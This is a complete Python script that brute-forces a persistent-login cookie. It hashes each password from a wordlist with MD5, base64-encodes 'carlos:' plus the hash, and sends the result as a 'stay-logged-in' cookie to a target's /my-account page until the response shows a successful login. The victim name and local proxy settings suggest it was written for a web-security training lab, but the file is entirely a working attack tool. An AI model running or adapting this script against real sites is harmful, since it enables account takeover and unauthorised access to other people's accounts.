import requests
import sys
import urllib3
import hashlib
import base64
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def auth_bypass(s,url):
	with open("password.txt","r") as f:
		for passwd in f:
			password=passwd.strip()
			md5_hash='carlos:'+hashlib.md5(password.encode('utf-8')).hexdigest()
			base_encode=base64.b64encode(bytes(md5_hash,"utf-8")).decode('utf-8')
			cookies={'stay-logged-in':base_encode}
			print(cookies)
			r=s.get(url+"/my-account",cookies=cookies,verify=False,proxies=proxies)
			sys.stdout.write(f"[+] trying password \r{password}")
			sys.stdout.flush()
			if "Log out" in r.text:
				print("[+] Successfully logged in as carlos with password ",password)
				sys.exit(-1)
		print("[-] Not successful")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	auth_bypass(s,url)
